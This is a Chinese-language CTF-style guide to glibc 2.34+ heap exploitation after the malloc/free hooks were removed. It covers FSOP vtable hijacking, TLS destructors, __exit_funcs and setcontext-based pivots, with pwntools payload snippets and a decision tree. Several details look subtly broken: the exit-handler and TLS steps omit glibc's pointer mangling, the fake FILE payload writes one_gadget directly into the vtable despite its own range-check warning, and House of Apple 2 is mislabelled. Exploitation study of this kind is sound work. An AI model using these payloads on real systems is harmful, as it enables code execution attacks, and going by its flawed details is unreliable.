# glibc 2.34+ 无 Hook 利用路径

glibc 2.34 移除了 `__free_hook`、`__malloc_hook`、`__realloc_hook`。这意味着传统的"改 hook 指向 system/one_gadget"路线在现代 libc 上彻底失效。本指南系统梳理 2.34+ 下的利用路径。

## 关键变化时间线

| glibc | 变化 | 影响 |
|-------|------|------|
| 2.27 | 引入 tcache | tcache poisoning 极简单 |
| 2.29 | tcache double-free 检查增强 | 需绕过 key 字段 |
| 2.31 | tcache key 检查 | double free 需清 key |
| 2.32 | **safe-linking**（fd 异或 PROTECT_PTR） | 需先 leak heap base |
| 2.33 | tcache 进一步加固 | — |
| **2.34** | **移除 __free_hook/__malloc_hook/__realloc_hook** | hook 路线作废 |
| 2.35+ | mprotect 限制、IO 利用加固 | 走 FSOP / exit handlers |

## 2.34+ 可用利用目标（按推荐度排序）

### 1. `_IO_2_1_stdout_` / `_IO_2_1_stdin_` 的 vtable 劫持（FSOP）
**推荐度：⭐⭐⭐⭐⭐**

这是 2.34+ 最主流的利用路径。通过伪造 `_IO_FILE` 结构 + 覆盖 vtable 指针，在 `printf`/`puts`/`fwrite`/`fgets` 等 IO 操作时劫持控制流。

```python
# 核心结构
_IO_FILE {
    int _flags;           // 偏移 0
    char* _IO_read_ptr;   // 偏移 8
    char* _IO_read_end;
    char* _IO_read_base;
    char* _IO_write_base;
    char* _IO_write_ptr;
    char* _IO_write_end;
    char* _IO_buf_base;
    char* _IO_buf_end;
    ...
    void* _vtable_offset; // 偏移 0xc8 (200)
    void* _lock;
    ...
    void** vtable;        // 偏移 0xd8 (216)
}
```

**利用步骤：**
1. 获得任意地址写（tcache poisoning + 任意分配）
2. 分配一个 chunk 到 `_IO_2_1_stdout_` 附近
3. 伪造 `_IO_FILE` 结构，设置 `_flags = 0xfbad1800`（触发 write）
4. 设置 `_IO_write_base = 0`，`_IO_write_ptr = libc_base + target`，可 leak
5. 或覆盖 vtable 指向伪造的 vtable，劫持 `_IO_overflow`/`_IO_finish` 到 one_gadget

```python
# 伪造 IO_FILE 触发 one_gadget
fake_file = b'/bin/sh\x00'  # _flags 位置放 /bin/sh
fake_file += p64(0) * 6      # _IO_read_* / _IO_write_*
fake_file += p64(libc.address + 0x1eb3d0)  # _IO_buf_base (任意)
fake_file += p64(0)          # _IO_buf_end
fake_file += p64(0) * 2      # _IO_save_base/_backup_base
fake_file += p64(0)          # _IO_save_end
fake_file += p64(0) * 4      # _markers/_chain/_fileno
fake_file += p64(0) * 4      # _flags2/_old_offset/_cur_column/_vtable_offset
fake_file += p64(0)          # _lock
fake_file += p64(0) * 9      # _offset/_codecvt/...
fake_file += p64(libc.address + one_gadget)  # vtable[3] = __overflow

# 注意：vtable 需要指向合法的 _IO_jump_t 结构，glibc 会做范围检查
```

### 2. `__call_tls_dtors` / TLS 析构函数
**推荐度：⭐⭐⭐⭐**

glibc 2.34 移除 hook 后，TLS 区域的析构函数成为新目标。`__call_tls_dtors` 在 `exit()` 时调用 TLS 模块的 destructor。

**利用：**
- 找到 TLS 区域中的 `dtor_list` 结构体
- 通过任意写覆盖函数指针
- 触发 `exit()`（return from main、`exit()` 调用）

```python
# TLS 结构（每个线程）
tls {
    ...
    dtor_list {
        func = <attacker controlled>  # 要覆盖的函数指针
        obj  = <argument>             # 传给 func 的参数
        next = ...
    }
}
```

### 3. `exit_handler` / `__exit_funcs`
**推荐度：⭐⭐⭐⭐**

`exit()` 会调用注册的退出处理函数（`atexit`/`on_exit` 注册的）。`__exit_funcs` 是一个链表，每个节点包含函数指针。

```c
struct exit_function {
    long int flavor;       // ef_free/ef_on/ef_at/ef_cxa
    union {
        void (*at)(void);
        void (*on)(int status, void *arg);
        void (*cxa)(void *arg);
        struct {
            void (*fn)(void *arg, int status);
            void *arg;
            void *dso_handle;
        } cxa;
    } func;
};
```

**利用：**
1. 任意写覆盖 `__exit_funcs` 链表节点的函数指针
2. 设置 `flavor = ef_cxa`（4），`func.cxa.fn = one_gadget`
3. 触发 `exit()`

### 4. `_IO_list_all` 链上的 `_IO_FILE` 劫持
**推荐度：⭐⭐⭐**

`_IO_list_all` 指向所有 `_IO_FILE` 的链表头。遍历链表时调用每个 file 的虚函数。通过伪造链表上的 `_IO_FILE`，可在遍历时劫持。

### 5. `malloc_hook` 的替代：`tcache_perthread_struct`
**推荐度：⭐⭐⭐**

`tcache_perthread_struct` 在 2.34+ 仍然存在，且包含 counts 数组和 entries 链表指针。通过覆盖 counts 可以绕过 tcache 检查，或覆盖 entries 实现任意分配。

### 6. `setcontext` + SROP 组合
**推荐度：⭐⭐⭐**

利用 `setcontext`（libc 中的 gadget）作为 stack pivot，然后执行 SROP。这是 House of Apple 2 的核心思路。

```python
# House of Apple 2 核心
# 1. 在可控内存伪造 ucontext_t 结构
# 2. 把 setcontext 当作 gadget，它会加载 rax 指向的 ucontext
# 3. ucontext 中设置 rsp/rip 指向 ROP 链
setcontext_ret = libc.address + 0x54f90  # setcontext 中的 ret gadget
payload  = p64(setcontext_ret)
payload += p64(0) * 5
payload += p64(0)        # r8
payload += p64(0)        # r9
payload += p64(0) * 4
payload += p64(rsp_value) # rsp
payload += p64(rip_value) # rip
```

## 2.34+ 实战决策树

```text
有任意写原语？
├─ 能写 _IO_FILE 区域？
│   ├─ 是 → FSOP（伪造 vtable，最高优先级）
│   └─ 否 → 找 TLS 析构或 exit_handler
├─ 能写 TLS 区域？
│   └─ 是 → __call_tls_dtors
├─ 能写 __exit_funcs？
│   └─ 是 → exit_handler（ef_cxa）
└─ 都不行？
    └─ 用 setcontext 做 stack pivot + SROP，或 ret2syscall 执行 execve
```

## 2.34+ 注意事项

1. **one_gadget 约束更难满足** — 2.34+ 的 one_gadget 约束极严，很多情况下不如直接 ret2libc system 或 ROP execve
2. **IO vtable 检查** — `_IO_vtable_check` 会验证 vtable 是否在合法范围内，必须指向 libc 内的合法 vtable 区域（或用 `_IO_str_jumps`/`_IO_wstr_jumps`）
3. **`/bin/sh` 获取** — 2.34+ libc 中仍有 `/bin/sh` 字符串，但地址需要 leak libc base 后计算
4. **ret2csu 失效** — 2.34+ 的 `__libc_csu_init` 结构变化，ret2csu gadget 不再通用，需重新找或用其他方式控制 rdx
5. **`__libc_start_main` 变化** — main 返回后走 `exit()` 路径，确保能触发 exit_handler 或 TLS dtor

## 调试技巧

```gdb
# pwndbg
heap bins        # 查看所有 bin
tcache          # 查看 tcache
vmmap           # 找 libc base、TLS 区域
search -p "_IO_2_1_stdout"  # 找 stdout 地址
p &__exit_funcs # 退出函数链表
p *(struct exit_function*)$ptr  # 查看 exit 函数节点

# 找 TLS 区域
pthread_self()  # 当前线程 TLS 基址
```

## 参考

- House of Apple 2：见 heap-techniques.md
- FSOP 详细：见 heap-fsop.md
- TLS dtor 利用：见 advanced-exploits-2.md 的 `__call_tls_dtors` 章节
